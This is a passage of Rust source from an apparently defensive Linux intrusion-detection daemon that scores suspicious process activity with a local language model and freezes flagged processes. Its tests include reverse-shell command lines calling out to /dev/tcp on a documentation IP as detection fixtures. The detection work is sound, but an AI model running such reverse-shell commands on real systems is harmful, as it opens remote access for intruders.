) -> Option<(Arc<JudgeQueue>, f64)> {
    let fixed: Option<f64> = std::env::var("NYREN_TEST_JUDGE_SCORE")
        .ok()
        .and_then(|v| v.parse().ok());
    let load = move || match fixed {
        Some(p) => Some(Box::new(TestJudge(p)) as Box<dyn Judge>),
        None => load_judge(&model, threshold),
    };
    start_judge(load, out, profile, print)
}

/// Test hook (`NYREN_TEST_JUDGE_SCORE`): every candidate scores this, for end-to-end runs that
/// need the model path to freeze deterministically.
struct TestJudge(f64);

impl Judge for TestJudge {
    fn name(&self) -> &str {
        "test-fixed-score"
    }
    fn threshold(&self) -> f64 {
        0.5
    }
    fn score(&mut self, _: &str) -> Result<f64, nyren_detect::judge::Error> {
        Ok(self.0)
    }
    fn summarize(&mut self, _: &str) -> Result<String, nyren_detect::judge::Error> {
        Ok(String::new())
    }
}

/// The model thread; `load` runs on it, as the model may not leave the thread it was made on.
fn start_judge(
    load: impl FnOnce() -> Option<Box<dyn Judge>> + Send + 'static,
    out: Arc<Out>,
    profile: Profile,
    print: bool,
) -> Option<(Arc<JudgeQueue>, f64)> {
    let rt = tokio::runtime::Handle::current();
    let queue = Arc::new(JudgeQueue {
        q: Mutex::new((VecDeque::new(), VecDeque::new())),
        ready: Condvar::new(),
    });
    let rx = queue.clone();
    let (ready_tx, ready_rx) = sync_channel(1);
    std::thread::spawn(move || {
        let Some(mut j) = load() else {
            let _ = ready_tx.send(None);
            return;
        };
        let _ = ready_tx.send(Some(j.threshold()));
        let j_name = j.name().to_owned();
        if let Some(u) = &out.uplink {
            u.set_model(&j_name);
        }
        let host = profile.context();
        // Test hook: a slow model, to see holds end without a verdict.
        let stall: Option<u64> = std::env::var("NYREN_TEST_JUDGE_SLEEP_MS")
            .ok()
            .and_then(|v| v.parse().ok());
        loop {
            let Job { mut c, guard } = rx.pop();
            let memory = out.fp.as_ref().and_then(|cfg| fpcheck::memory(cfg, &c));
            if let Some(m) = &memory {
                eprintln!(
                    "nyrend: model prompt for pid {} carries the fp_check memory of {} ({} bytes)",
                    c.target.pid,
                    nyren_detect::fpcheck::Rearm::key(&c),
                    m.len()
                );
            }
            let prompt = decide::verdict_prompt_with(&host, &c, memory.as_deref());
            let t = std::time::Instant::now();
            out.stamp(c.target.pid, |s| s.judge_start = Some(mono_ns()));
            if let Some(ms) = stall {
                std::thread::sleep(Duration::from_millis(ms));
            }
            // The tree's candidate goes no further: the next one that waited on it is judged.
            let pass = |c: &Candidate, why: &str| {
                out.unhold(c.target.pid, true, c.target.start, why);
                for w in out.release(&c.window.root) {
                    if let Some(w) = out.enter(w) {
                        out.stamp(w.target.pid, |t| t.queued = Some(mono_ns()));
                        rx.push(Job { c: w, guard: None });
                    }
                }
            };
            let p = match j.score(&prompt) {
                Ok(p) => p,
                Err(e) => {
                    eprintln!("nyrend: model failed: {e}");
                    if guard.is_none() {
                        pass(&c, "model failed");
                    }
                    continue;
                }
            };
            let ms = t.elapsed().as_millis();
            out.stamp(c.target.pid, |s| s.judge_end = Some(mono_ns()));
            let thr = j.threshold();
            let mode = out.mode;
            let path = guard.is_none().then(|| {
                let path = decide::decide(
                    &c,
                    None,
                    false,
                    &profile,
                    |pid, hint| hint.map(str::to_owned).or_else(|| unit(pid)),
                    fragment,
                    thr,
                    Some(p),
                    mode,
                );
                decide::advise(path, mode)
            });
            let malicious = path.as_ref().map_or(p >= thr, DecisionPath::reports);
            if print {
                println!(
                    "verdict rule={} pid={} {:?} prior={:.2} model={p:.2} in {ms} ms{}",
                    c.rule,
                    c.target.pid,
                    c.decision,
                    c.score,
                    if guard.is_some() {
                        " (guard froze)"
                    } else {
                        ""
                    }
                );
            }
            if guard.is_none() {
                if out.attach(&c) {
                    continue;
                }
                if malicious && out.gone(&c) {
                    pass(&c, "nothing left to contain");
                    continue;
                }
                if !malicious || !out.claim(c.target.pid) {
                    pass(&c, "benign");
                    continue;
                }
            }
            // Summaries only when no verdict is waiting: generation is slow under load.
            let summarize = |j: &mut Box<dyn Judge>, c: &Candidate| {
                if !rx.is_empty() {
                    return None;
                }
                j.summarize(&format!(
                    "{host}\n\n{}",
                    nyren_detect::judge::summary_prompt(&c.window)
                ))
                .ok()
                .filter(|s| !s.is_empty())
            };
            let verdict = |summary: Option<String>| verdict_action(&j_name, p, thr, ms, summary);
            match guard {
                // A guard froze it: the model's opinion goes up with `contained`, agree or not.
                Some(Guarded {
                    inc,
                    frozen,
                    mut actions,
                    thawable,
                }) => {
                    // The verdict goes up at once: no summary, which can take seconds under load.
                    actions.push(verdict(None));
                    if frozen {
                        let timings = out.timings(c.target.pid, "guard", Some(&c.rule));
                        out.contained(&c, &inc, actions, timings, thawable);
                    }
                }
                // The model decided: freeze, then the summary (or report-only for a core unit).
                None => {
                    c.reason = format!(
                        "{}; candidate rule {} (prior {:.2})",
                        c.reason, c.rule, c.score
                    );
                    // A confirmed known-bad pattern keeps its kind; anything else is an anomaly.
                    if c.decision == Decision::Ambiguous {
                        c.kind = Kind::Anomaly;
                    }
                    let prior = c.score;
                    c.score = p;
                    let pid = c.target.pid;
                    if matches!(path, Some(DecisionPath::Advisory { .. })) {
                        out.advise(&mut c, verdict(None));
                    } else if !path.as_ref().is_some_and(DecisionPath::freezes) {
                        out.core_not_frozen(&mut c, Some(verdict(None)));
                        pass(&c, "core system unit");
                    } else {
                        let target;
                        let (inc, frozen, mut actions) = if alive(pid) {
                            target = target_of(&out.cgroup_root, &c);
                            let r =
                                rt.block_on(out.contain_target(&c, target.clone(), describe(&c)));
                            // A unit is frozen as a cgroup, which holds the process now; a pid
                            // freeze is a SIGSTOP of its own, so ours must not resume it. But if
                            // containment was refused (a protected process), resume our pre-verdict
                            // SIGSTOP rather than leave it stopped with nothing to thaw it.
                            out.unhold(
                                pid,
                                target.unit.is_some() || !r.1,
                                c.target.start,
                                "malicious, contained",
                            );
                            r
                        } else {
                            out.unhold(pid, false, c.target.start, "exited before the verdict");
                            let what;
                            (target, what) = rest_of_tree(&out.cgroup_root, &c);
                            c.reason = format!(
                                "{}; pid {pid} exited before the verdict, contained {what} instead",
                                c.reason
                            );
                            rt.block_on(out.contain_target(&c, target.clone(), what))
                        };
                        // The incident goes up at once; the summary (slow under load) follows on `contained`.
                        let timings = out.timings(pid, "model", None);
                        let mut reported = actions.clone();
                        reported.push(verdict(None));
                        let thawable = decide::thawable(&c, None);
                        out.anomaly(
                            &c,
                            &inc,
                            frozen,
                            &reported,
                            "model",
                            (timings.clone(), thawable),
                        );
                        out.open(&c.window.root, &inc, &target, frozen);
                        if frozen {
                            fpcheck::start(
                                &out,
                                &rt,
                                fpcheck::Frozen {
                                    path: "model",
                                    rule: None,
                                    inc: inc.clone(),
                                    c: c.clone(),
                                    model: j_name.clone(),
                                    score: p,
                                    threshold: thr,
                                    prior,
                                    thawable,
                                    frozen_ns: out
                                        .stamps
                                        .lock()
                                        .unwrap()
                                        .get(&pid)
                                        .and_then(|t| t.frozen)
                                        .unwrap_or_else(mono_ns),
                                    fingerprint: None,
                                },
                            );
                            let summary = summarize(&mut j, &c);
                            actions.push(verdict(summary));
                            out.contained(&c, &inc, actions, timings, thawable);
                        }
                    }
                }
            }
        }
    });
    let t = ready_rx.recv().ok().flatten()?;
    Some((queue, t))
}

/// The model's verdict as a trace action. The control plane reads `ok` and the text before the
/// first ';' (ending in ": benign" or ": malicious"): keep the format.
fn verdict_action(judge: &str, p: f64, thr: f64, ms: u128, summary: Option<String>) -> Action {
    let malicious = p >= thr;
    Action {
        action: "model_verdict".into(),
        target: format!(
            "{judge} {p:.2} {} {thr:.2} in {ms} ms: {}{}",
            if malicious { ">=" } else { "<" },
            if malicious { "malicious" } else { "benign" },
            summary.map(|s| format!("; {s}")).unwrap_or_default()
        ),
        ok: malicious,
        ts: now(),
    }
}

/// The line printed once the model is loaded. packaging/image-test.sh checks the model's file
/// name, "loaded" and the threshold in it: keep those as they are.
#[cfg(any(feature = "llama", test))]
fn model_loaded_line(name: &str, size_mib: Option<u64>, ms: u128, threshold: f64) -> String {
    let size = size_mib
        .map(|mib| format!(" ({mib} MiB)"))
        .unwrap_or_default();
    format!("nyrend: model {name}{size} loaded in {ms} ms, threshold {threshold}")
}

#[cfg(feature = "llama")]
fn load_judge(model: &std::path::Path, threshold: Option<f64>) -> Option<Box<dyn Judge>> {
    let mut cfg = nyren_detect::JudgeConfig::new(model);
    let file_name = model
        .file_name()
        .map_or(String::new(), |n| n.to_string_lossy().into_owned());
    cfg.threshold = threshold.unwrap_or_else(|| decide::model_threshold(&file_name));
    let t = std::time::Instant::now();
    let size_mib = std::fs::metadata(model)
        .ok()
        .map(|m| m.len() / (1024 * 1024));
    match nyren_detect::llama::LlamaJudge::load(cfg) {
        Ok(j) => {
            eprintln!(
                "{}",
                model_loaded_line(j.name(), size_mib, t.elapsed().as_millis(), j.threshold())
            );
            Some(Box::new(j))
        }
        Err(e) => {
            eprintln!("nyrend: load model {}: {e}", model.display());
            None
        }
    }
}

#[cfg(not(feature = "llama"))]
fn load_judge(model: &std::path::Path, _: Option<f64>) -> Option<Box<dyn Judge>> {
    eprintln!(
        "nyrend: built without the llama feature, ignoring model {}",
        model.display()
    );
    None
}

/// The detect and proto enums share variant names.
fn convert<A: serde::Serialize, B: serde::de::DeserializeOwned>(a: A) -> B {
    serde_json::from_value(serde_json::to_value(a).unwrap()).unwrap()
}

fn describe(c: &Candidate) -> String {
    format!("pid {} ({})", c.target.pid, c.target.comm)
}

fn trace(c: &Candidate, actions: Vec<Action>) -> Trace {
    let events = &c.window.events;
    let last = events
        .iter()
        .rev()
        .find(|e| e.proc.pid == c.target.pid)
        .or(events.last());
    let mut process_tree = Vec::new();
    if let Some(e) = last {
        let p = &e.proc;
        let chain: Vec<_> = p.ancestry.iter().rev().collect();
        for (i, (pid, comm)) in chain.iter().enumerate() {
            let ppid = if i == 0 { 0 } else { chain[i - 1].0 };
            process_tree.push(ProcNode {
                pid: *pid,
                ppid,
                comm: comm.clone(),
                ..ProcNode::default()
            });
        }
        process_tree.push(ProcNode {
            pid: p.pid,
            ppid: p.ppid,
            comm: p.comm.clone(),
            exe: p.exe.clone(),
            argv: p.cmdline.split(' ').map(str::to_owned).collect(),
            uid: p.uid,
            unit: p.unit.clone(),
        });
    }
    let mut files = Vec::new();
    let mut network = Vec::new();
    for e in events {
        match &e.kind {
            EventKind::Open { path, write } => files.push(FileAccess {
                path: path.clone(),
                op: if *write { FileOp::Write } else { FileOp::Read },
            }),
            EventKind::Exec { filename, .. } => files.push(FileAccess {
                path: filename.clone(),
                op: FileOp::Exec,
            }),
            EventKind::Connect { proto, dst } => network.push(NetConn {
                proto: match proto {
                    nyren_detect::Proto::Tcp => Proto::Tcp,
                    nyren_detect::Proto::Udp => Proto::Udp,
                },
                dst: dst.to_string(),
                pid: e.proc.pid,
            }),
            _ => {}
        }
    }
    let trigger = last
        .map(|e| Trigger {
            syscall: syscall(&e.kind).into(),
            ts: rfc3339(e.ts),
            pid: e.proc.pid,
            detail: c.signal.clone(),
        })
        .unwrap_or_default();
    Trace {
        process_tree,
        trigger,
        files,
        network,
        actions,
        truncated: false,
    }
}

fn syscall(k: &EventKind) -> &'static str {
    match k {
        EventKind::Exec { .. } => "execve",
        EventKind::Exit => "exit",
        EventKind::Connect { .. } => "connect",
        EventKind::Open { .. } => "openat",
        EventKind::Ptrace { .. } => "ptrace",
        EventKind::ModuleLoad { .. } => "init_module",
        EventKind::Bpf { .. } => "bpf",
        EventKind::SetUid { .. } => "setuid",
    }
}

fn print_event(ev: &Event) {
    let p = &ev.proc;
    match &ev.kind {
        EventKind::Exec { filename, .. } => println!(
            "exec pid={} ppid={} uid={} comm={} filename={} cmdline={:?}",
            p.pid, p.ppid, p.uid, p.comm, filename, p.cmdline
        ),
        k => println!("{} pid={} comm={}", syscall(k), p.pid, p.comm),
    }
}

/// Six random hex digits, fresh per daemon start.
fn run_id() -> String {
    // At least 128 bits of randomness: a run id must not collide with one a previous run
    // persisted in a held record, or a stale pending incident could merge into a fresh incident
    // that reused the id. The kernel uuid is 128 random bits; the fallback mixes the wall-clock
    // nanoseconds with the pid (time + start, distinct per run) when /proc is unavailable.
    fs::read_to_string("/proc/sys/kernel/random/uuid")
        .map(|u| u.chars().filter(char::is_ascii_hexdigit).take(32).collect())
        .unwrap_or_else(|_| {
            let nanos = std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map_or(0, |d| d.as_nanos());
            format!("{:032x}", nanos ^ ((std::process::id() as u128) << 96))
        })
}

fn now() -> String {
    humantime::format_rfc3339_millis(SystemTime::now()).to_string()
}

fn rfc3339(ns: u64) -> String {
    humantime::format_rfc3339_millis(UNIX_EPOCH + Duration::from_nanos(ns)).to_string()
}

/// Wall-clock time, ancestry and unit for events from the other hooks, as for exec.
pub fn enrich(mut ev: Event) -> Event {
    ev.ts = kernel_to_wall(ev.ts);
    if let EventKind::Exec { argv, .. } = &mut ev.kind {
        redact(argv);
    }
    let mut words: Vec<String> = ev.proc.cmdline.split(' ').map(str::to_owned).collect();
    if redact(&mut words) {
        ev.proc.cmdline = words.join(" ");
    }
    if ev.proc.ancestry.is_empty() {
        ev.proc.ancestry = ancestry(ev.proc.ppid);
    }
    // Only an event that was not already enriched (unit still None) needs resolving; the label
    // and the trust unit are resolved together from ONE cgroup read, so a non-system process
    // (legitimately `system_unit == None`) is not re-read on every event. A readable cgroup is
    // authoritative: the LABEL falls back to the nearest ancestor's label only when /proc is gone
    // (display parity), while the trust unit is the process's OWN cgroup only, never an ancestor's.
    if ev.proc.unit.is_none() {
        match crate::enrich::proc_cgroup_path(ev.proc.pid) {
            Some(path) => {
                ev.proc.unit = nyren_common::label_unit(&path).map(str::to_owned);
                ev.proc.system_unit = crate::enrich::host_unit_of(&path);
            }
            None => {
                ev.proc.unit = ev
                    .proc
                    .ancestry
                    .iter()
                    .find_map(|(pid, _)| crate::enrich::proc_unit(*pid));
            }
        }
    }
    ev
}

const SECRET_FLAGS: &[&str] = &[
    "--auth-key",
    "--authkey",
    "--token",
    "--password",
    "--passwd",
    "--secret",
    "--api-key",
];

/// Masks secret-looking arguments; true if anything changed.
fn redact(argv: &mut [String]) -> bool {
    let mut changed = false;
    let mut next = false;
    for a in argv.iter_mut() {
        let lower = a.to_ascii_lowercase();
        if next || a.starts_with("tskey-") {
            *a = "<redacted>".into();
            changed = true;
            next = false;
            continue;
        }
        if let Some(flag) = SECRET_FLAGS.iter().find(|f| lower.starts_with(*f)) {
            if lower.len() == flag.len() {
                next = true;
            } else if lower.as_bytes()[flag.len()] == b'=' {
                *a = format!("{}=<redacted>", &a[..flag.len()]);
                changed = true;
            }
        }
    }
    changed
}

/// When each stage of a candidate happened, monotonic ns.
#[derive(Clone, Copy, Default)]
struct Stamps {
    event: u64,
    picked: u64,
    hold: Option<u64>,
    queued: Option<u64>,
    judge_start: Option<u64>,
    judge_end: Option<u64>,
    decided: Option<u64>,
    frozen: Option<u64>,
}

fn clock_offset() -> u64 {
    static OFFSET: OnceLock<u64> = OnceLock::new();
    *OFFSET.get_or_init(|| wall_ns().saturating_sub(mono_ns()))
}

/// `bpf_ktime_get_ns` (CLOCK_MONOTONIC) to wall-clock ns.
fn kernel_to_wall(ns: u64) -> u64 {
    ns + clock_offset()
}

fn wall_to_kernel(ns: u64) -> u64 {
    ns.saturating_sub(clock_offset())
}

fn mono_ns() -> u64 {
    let mut t = libc::timespec {
        tv_sec: 0,
        tv_nsec: 0,
    };
    // SAFETY: clock_gettime writes into the timespec.
    unsafe { libc::clock_gettime(libc::CLOCK_MONOTONIC, &mut t) };
    t.tv_sec as u64 * 1_000_000_000 + t.tv_nsec as u64
}

fn wall_ns() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap_or_default()
        .as_nanos() as u64
}

fn ancestry(ppid_: u32) -> Vec<(u32, String)> {
    let mut out = Vec::new();
    let mut cur = ppid_;
    while cur > 0 && out.len() < nyren_detect::event::ANCESTRY_MAX {
        let comm = fs::read_to_string(format!("/proc/{cur}/comm"))
            .map(|s| s.trim().to_owned())
            .unwrap_or_default();
        out.push((cur, comm));
        cur = ppid(cur).unwrap_or(0);
    }
    out
}

fn ppid(pid: u32) -> Option<u32> {
    let status = fs::read_to_string(format!("/proc/{pid}/status")).ok()?;
    status
        .lines()
        .find_map(|l| l.strip_prefix("PPid:"))
        .and_then(|v| v.trim().parse().ok())
}

/// The unit's FragmentPath (`systemctl show`); `None` when it has none or systemctl fails.
fn fragment(unit: &str) -> Option<String> {
    let out = std::process::Command::new("systemctl")
        .args(["show", "-p", "FragmentPath", "--value", "--", unit])
        .output()
        .ok()?;
    let path = String::from_utf8_lossy(&out.stdout).trim().to_owned();
    (out.status.success() && !path.is_empty()).then_some(path)
}

fn unit(pid: u32) -> Option<String> {
    let cg = fs::read_to_string(format!("/proc/{pid}/cgroup")).ok()?;
    let path = cg.lines().find_map(|l| l.strip_prefix("0::"))?;
    nyren_common::system_unit(path).map(str::to_owned)
}

#[cfg(test)]
mod tests {
    use super::*;
    use nyren_detect::{Window, judge::Error};

    #[test]
    fn model_loaded_line_keeps_what_image_test_reads() {
        let name = "granite-4.0-350m-Q4_K_M.gguf";
        assert_eq!(
            model_loaded_line(name, Some(226), 1515, 0.9),
            "nyrend: model granite-4.0-350m-Q4_K_M.gguf (226 MiB) loaded in 1515 ms, threshold 0.9"
        );
        assert_eq!(
            model_loaded_line(name, None, 1515, 0.9),
            "nyrend: model granite-4.0-350m-Q4_K_M.gguf loaded in 1515 ms, threshold 0.9"
        );
        assert!(
            model_loaded_line(name, Some(1), 2, 0.85).ends_with(" loaded in 2 ms, threshold 0.85")
        );
    }

    struct Fixed(f64);

    impl Judge for Fixed {
        fn name(&self) -> &str {
            "fixed"
        }
        fn threshold(&self) -> f64 {
            0.9
        }
        fn score(&mut self, _: &str) -> Result<f64, Error> {
            Ok(self.0)
        }
        fn summarize(&mut self, _: &str) -> Result<String, Error> {
            Ok("a summary".into())
        }
    }

    fn out() -> Arc<Out> {
        out_at("/nonexistent")
    }

    fn out_at(cgroup_root: impl Into<PathBuf>) -> Arc<Out> {
        Arc::new(out_with(cgroup_root, None, None))
    }

    fn out_with(
        cgroup_root: impl Into<PathBuf>,
        uplink: Option<Uplink>,
        fp: Option<fpcheck::FpCfg>,
    ) -> Out {
        let cgroup_root: PathBuf = cgroup_root.into();
        Out {
            vm_id: "vm".into(),
            vm_short: "vm".into(),
            run: "run".into(),
            seq: Mutex::new((0, 0)),
            uplink,
            // The executor shares the Out's cgroup root, so a unit freeze/reassert in a scratch
            // cgroup tree is recognised (default `/proc` is kept for pid identity checks).
            contain: Arc::new(Mutex::new(CrateContain::for_test(cgroup_root.clone()))),
            print: false,
            dry_run: false,
            mode: decide::Mode::RulesThenModel,
            frozen: Mutex::new(HashSet::new()),
            trees: Mutex::new(HashMap::new()),
            preverdict: Mutex::new(contain::Preverdict::new(
                contain::Config::default().proc_root,
            )),
            stamps: Mutex::new(HashMap::new()),
            hold: None,
            core: Mutex::new(HashMap::new()),
            cgroup_root,
            sink: Some(Mutex::new(Vec::new())),
            fp,
            evidence: Arc::new(Registry::new(
                &nyren_detect::profile::Evidence {
                    access: nyren_detect::profile::EvidenceAccess::Off,
                    ..Default::default()
                },
                "/nonexistent/nyren-test-store",
                Limits::default(),
            )),
            tamper: AtomicU64::new(0),
            undone: AtomicU64::new(0),
        }
    }

    fn candidate(pid: u32) -> Candidate {
        Candidate {
            decision: Decision::Signature,
            kind: Kind::SuspiciousExec,
            lane: Lane::Process,
            score: 1.0,
            rule: "no_exec_from_tmp".into(),
            also: Vec::new(),
            signal: "harness-sleep exec /tmp/harness-sleep".into(),
            reason: "rule no_exec_from_tmp matched".into(),
            target: nyren_detect::Target {
                pid,
                comm: "harness-sleep".into(),
                unit: Some("harness-svc.service".into()),
                system_unit: None,
                start: None,
            },
            window: Window {
                root: "unit:harness-svc.service".into(),
                events: Vec::new(),
            },
        }
    }

    /// Runs `f` in a thread and fails (rather than stalling CI) if it does not finish in `secs` —
    /// so a lock-order regression on a pre-verdict path that would deadlock is caught as a test
    /// failure. Drives each path THROUGH THE PIPELINE (the level at which the locks are taken).
    fn within<F: FnOnce() + Send + 'static>(secs: u64, f: F) {
        let (tx, rx) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            f();
            let _ = tx.send(());
        });
        assert!(
            rx.recv_timeout(Duration::from_secs(secs)).is_ok(),
            "pre-verdict path did not complete within {secs}s (deadlock?)"
        );
    }

    fn out_holding() -> Arc<Out> {
        let mut o = out_with("/nonexistent", None, None);
        o.hold = Some(Duration::from_millis(1));
        Arc::new(o)
    }

    /// The recycled arm (hold → gated release via resume_gated) must not deadlock on the
    /// pre-verdict lock — the exact regression a prior round shipped.
    #[test]
    fn recycled_arm_runs_to_completion() {
        let out = out_holding();
        let mut child = std::process::Command::new("sleep")
            .arg("30")
            .spawn()
            .unwrap();
        let pid = child.id();
        let mut c = candidate(pid);
        c.target.start = Some(1); // deliberately wrong → Recycled → immediate gated release
        let o = out.clone();
        within(5, move || o.hold(&c));
        child.kill().ok();
        child.wait().ok();
    }

    /// Expiry (pre-verdict lock + executor gate via resume_gated) must run to completion.
    #[test]
    fn expiry_runs_to_completion() {
        let out = out_holding();
        let mut child = std::process::Command::new("sleep")
            .arg("30")
            .spawn()
            .unwrap();
        let pid = child.id();
        let mut c = candidate(pid);
        c.target.unit = None;
        out.hold(&c);
        std::thread::sleep(Duration::from_millis(5)); // past the 1ms hold window
        let o = out.clone();
        within(5, move || o.expire_holds());
        child.kill().ok();
        child.wait().ok();
    }

    /// Field 22 (start time) of `/proc/<pid>/stat`, counting from the last ')' so a comm with
    /// spaces/parens can't fool it.
    fn proc_start_of(pid: u32) -> Option<u64> {
        let s = std::fs::read_to_string(format!("/proc/{pid}/stat")).ok()?;
        let after = &s[s.rfind(')')? + 1..];
        after.split_whitespace().nth(19)?.parse().ok()
    }

    /// Field 3 (state char) of `/proc/<pid>/stat`: 'T' is stopped, 'R'/'S' running/sleeping.
    fn proc_state_of(pid: u32) -> Option<char> {
        let s = std::fs::read_to_string(format!("/proc/{pid}/stat")).ok()?;
        let tail = &s[s.rfind(')')? + 1..];
        tail.split_whitespace().next()?.chars().next()
    }

    /// Polls up to `secs` until `pid`'s state satisfies `want` on a DEFINITE read (an unreadable
    /// `/proc` never counts). Used to confirm a real stop ('T') and a real resume (not 'T').
    fn state_within(pid: u32, secs: u64, want: impl Fn(char) -> bool) -> bool {
        let deadline = std::time::Instant::now() + Duration::from_secs(secs);
        while std::time::Instant::now() < deadline {
            if matches!(proc_state_of(pid), Some(s) if want(s)) {
                return true;
            }
            std::thread::sleep(Duration::from_millis(20));
        }
        false
    }

    /// A benign-verdict unhold (resume path through resume_gated) must run to completion AND
    /// actually resume the child — it passes the real start so the identity-matched release fires.
    #[test]
    fn verdict_unhold_runs_to_completion() {
        let out = out_holding();
        let mut child = std::process::Command::new("sleep")
            .arg("30")
            .spawn()
            .unwrap();
        let pid = child.id();
        let start = proc_start_of(pid);
        let mut c = candidate(pid);
        c.target.unit = None;
        out.hold(&c);
        // Establish the stop first, so the resume assertion proves a real stop→resume transition.
        assert!(
            state_within(pid, 2, |s| s == 'T'),
            "the hold did not stop the child"
        );
        let o = out.clone();
        within(5, move || {
            assert!(
                o.unhold(pid, true, start, "benign"),
                "the hold should be released by its own candidate"
            );
        });
        // And it must actually resume the child (a confirmed non-'T' read), not merely drop the hold.
        assert!(
            state_within(pid, 2, |s| s != 'T'),
            "the child was not resumed (still stopped) after a benign verdict"
        );
        child.kill().ok();
        child.wait().ok();
    }

    /// A control-plane Thaw landing AFTER the executor adopted an incident but BEFORE
    /// apply_reconcile runs (the restore-vs-uplink / retry-vs-apply gap): the executor no longer
    /// holds it, so apply_reconcile must skip it — no tree re-opened (so tamper re-assert cannot
    /// re-stop a process the executor released), nothing left stuck.
    #[test]
    fn a_thaw_between_adopt_and_apply_is_not_re_marked_or_re_opened() {
        let out = out();
        // The executor (CrateContain::default) holds nothing, as if "i1" was just thawed.
        let report = contain::Reconcile {
            readopted: vec![contain::Readopted {
                incident: "i1".into(),
                targets: vec![contain::Target {
                    pid: Some(424242),
                    comm: Some("x".into()),
                    unit: None,
                    start: Some(1),
                }],
            }],
            ..Default::default()
        };
        out.apply_reconcile(report);
        assert!(
            out.trees.lock().unwrap().is_empty(),
            "a thawed incident must not be re-opened for reassert"
        );
    }

    /// A guard freeze is followed by a `contained` carrying the model's verdict and its times.
    #[tokio::test]
    async fn guard_verdict_goes_up_with_contained() {
        let out = out();
        let (q, _) = start_judge(
            || Some(Box::new(Fixed(0.95))),
            out.clone(),
            Profile::strict(),
            false,
        )
        .unwrap();
        let c = candidate(4242);
        out.stamps.lock().unwrap().insert(
            4242,
            Stamps {
                event: 1_000,
                picked: 2_000,
                decided: Some(3_000),
                frozen: Some(4_000),
                queued: Some(5_000),
                ..Stamps::default()
            },
        );
        let freeze = Action {
            action: "freeze".into(),
            target: "pid 4242 (harness-sleep)".into(),
            ok: true,
            ts: now(),
        };
        q.push(Job {
            c,
            guard: Some(Guarded {
                inc: "inc-1".into(),
                frozen: true,
                actions: vec![freeze],
                thawable: Some(false),
            }),
        });
        let mut contained = None;
        for _ in 0..200 {
            if let Some(e) = out.sink.as_ref().unwrap().lock().unwrap().first() {
                contained = Some(e.clone());
                break;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        let e = contained.expect("no contained sent");
        assert_eq!(e.incident_id.as_deref(), Some("inc-1"));
        let EventBody::Contained(c) = e.body else {
            panic!("not contained: {e:?}")
        };
        let actions = c.trace.unwrap().actions;
        let verdict = actions
            .iter()
            .find(|a| a.action == "model_verdict")
            .unwrap();
        assert!(verdict.ok, "{verdict:?}");
        let t = c.timings.unwrap();
        assert_eq!(
            (t.path.as_str(), t.rule.as_deref()),
            ("guard", Some("no_exec_from_tmp"))
        );
        assert!(t.judge_us.is_some() && t.judge_wait_us.is_some());
        assert_eq!(t.event_to_freeze_us, Some(3));
        assert_eq!(c.thawable, Some(false));
    }

    fn event(unit: &str, ancestry: &[&str], comm: &str, kind: EventKind) -> Event {
        Event {
            ts: 1,
            proc: ProcInfo {
                pid: 700,
                ppid: 600,
                comm: comm.into(),
                exe: format!("/usr/bin/{comm}"),
                uid: 33,
                cmdline: comm.into(),
                ancestry: ancestry
                    .iter()
                    .enumerate()
                    .map(|(i, c)| (600 - i as u32, (*c).to_owned()))
                    .collect(),
                unit: Some(unit.into()),
                system_unit: None,
                start: None,
            },
            kind,
        }
    }

    fn sh(argv: &[&str]) -> EventKind {
        EventKind::Exec {
            filename: "/bin/sh".into(),
            argv: argv.iter().map(|a| (*a).to_owned()).collect(),
        }
    }

    /// Runs one event through the prefilter and [`decide::candidate`], as `push` does.
    fn decided(ev: Event, custom: Option<crate::profile::Rule>) -> Option<(Candidate, bool)> {
        let mut pf = Prefilter::new(PrefilterConfig {
            learning_ns: None,
            ..Default::default()
        });
        let (proc, lane) = (ev.proc.clone(), ev.kind.lane());
        let what = decide::describe_event(&ev);
        let shell = reverse_shell(&ev);
        let found = pf.push(ev);
        decide::candidate(found, custom.as_ref(), shell, &proc, lane, &what, || {
            pf.window_of(&proc)
        })
    }

    /// The reverse-shell shape from a service is a guard; the e2e trigger A shell is not.
    #[test]
    fn reverse_shell_shape_is_a_guard() {
        let rev = event(
            "php8.3-fpm.service",
            &["php-fpm8.3", "systemd"],
            "sh",
            sh(&["sh", "-c", "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1"]),
        );
        let (c, guard) = decided(rev, None).unwrap();
        assert!(guard);
        assert_eq!(
            (c.rule.as_str(), c.kind, c.score),
            ("reverse_shell_shape", Kind::ReverseShell, 1.0)
        );
        let trigger_a = event(
            "harness-svc.service",
            &["systemd"],
            "sh",
            sh(&[
                "/bin/sh",
                "-c",
                "cat /var/lib/nyren-e2e/decoy >/dev/null; curl -s -o /dev/null http://127.0.0.1:18080/; sleep 600",
            ]),
        );
        if let Some((c, guard)) = decided(trigger_a, None) {
            assert!(!guard, "trigger A must go to the model, got {}", c.rule);
        }
        let ssh = event(
            "session-3.scope",
            &["bash", "sshd-session", "sshd"],
            "bash",
            sh(&["bash", "-c", "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1"]),
        );
        assert!(decided(ssh, None).is_none_or(|(_, g)| !g));
    }

    /// Recorded windows replayed through the prefilter and [`decide::candidate`] as `push` does: the
    /// service-origin reverse shells freeze on the guard path, the rest do not.
    #[test]
    fn recorded_windows_through_decide() {
        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("../nyren-detect/fixtures");
        for f in nyren_detect::eval::load(&dir).unwrap() {
            let mut pf = Prefilter::new(PrefilterConfig {
                learning_ns: None,
                ..Default::default()
            });
            let mut guarded = Vec::new();
            for ev in f.events {
                let (proc, lane) = (ev.proc.clone(), ev.kind.lane());
                let what = decide::describe_event(&ev);
                let shell = reverse_shell(&ev);
                let found = pf.push(ev);
                if let Some((c, true)) =
                    decide::candidate(found, None, shell, &proc, lane, &what, || {
                        pf.window_of(&proc)
                    })
                {
                    guarded.push((c.rule, c.kind, c.score));
                }
            }
            let want: &[_] = match f.label.file.as_str() {
                "malicious/reverse_shell-bash_dev_tcp_from_php.jsonl"
                | "malicious/reverse_shell-socat_exec.jsonl" => {
                    &[("reverse_shell_shape", Kind::ReverseShell)]
                }
                "malicious/persistence-ld_so_preload.jsonl" => {
                    &[("preload_write", Kind::Persistence)]
                }
                _ => &[],
            };
            let got: Vec<_> = guarded.iter().map(|(r, k, _)| (r.as_str(), *k)).collect();
            assert_eq!(got.first(), want.first(), "{}", f.label.file);
